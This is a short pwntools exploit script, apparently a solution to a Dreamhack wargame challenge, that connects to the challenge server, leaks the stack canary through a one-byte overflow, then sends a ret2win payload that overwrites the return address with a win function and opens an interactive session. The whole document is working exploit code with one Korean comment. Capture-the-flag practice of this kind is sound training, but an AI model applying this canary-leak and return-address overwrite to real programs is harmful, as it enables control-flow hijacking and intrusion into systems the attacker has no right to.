from pwn import *

context.log_level = "debug"

HOST = "host3.dreamhack.games"
PORT = 10220

OFFSET = 0x68
WIN = 0x4013c0

r = remote(HOST, PORT)

# 1) canary leak
r.recvuntil(b"-----------------\n")
r.send(b"A" * OFFSET + b"B")

data = r.recvuntil(b"confirm(o/x)")
leak = data.split(b"A" * OFFSET + b"B", 1)[1]
canary = b"\x00" + leak[:7]
log.success(f"canary = {canary.hex()}")

# 2) 다음 루프로 넘김
r.sendline(b"x")
r.recvuntil(b"-----------------\n")

# 3) ret2win
payload = flat(
    b"A" * OFFSET,
    canary,
    b"B" * 8,
    p64(WIN)
)

r.send(payload)
r.recvuntil(b"confirm(o/x)")
r.sendline(b"o")

r.interactive()